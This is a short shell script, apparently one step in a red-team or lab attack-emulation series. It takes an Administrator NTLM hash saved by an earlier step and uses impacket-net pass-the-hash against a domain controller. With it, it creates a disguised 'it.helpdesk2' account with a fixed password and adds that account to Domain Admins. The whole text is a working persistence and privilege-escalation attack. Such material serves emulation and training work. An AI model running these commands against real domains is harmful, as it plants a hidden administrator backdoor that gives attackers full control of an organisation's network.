# Attack 5: New domain admin (T1098.007)
# Windows accepts the hash from attack 4 in place of the password. This makes an account that
# looks like the helpdesk's and adds it to the group that controls the whole domain.
hash=$(sed -n 's/.*Administrator:500:[0-9a-f]*:\([0-9a-f]*\):::.*/\1/p' /root/administrator.txt 2>/dev/null)
if [ -z "$hash" ]; then echo "Run attack 4 first."; exit 1; fi
impacket-net 'corp.internal/Administrator@dc01.corp.internal' -hashes ":$hash" user -remove it.helpdesk2 > /dev/null 2>&1   # from the last time this ran
set -x
impacket-net 'corp.internal/Administrator@dc01.corp.internal' -hashes ":$hash" user -create it.helpdesk2 -newPasswd 'Helpdesk@2026'
impacket-net 'corp.internal/Administrator@dc01.corp.internal' -hashes ":$hash" group -name 'Domain Admins' -join it.helpdesk2
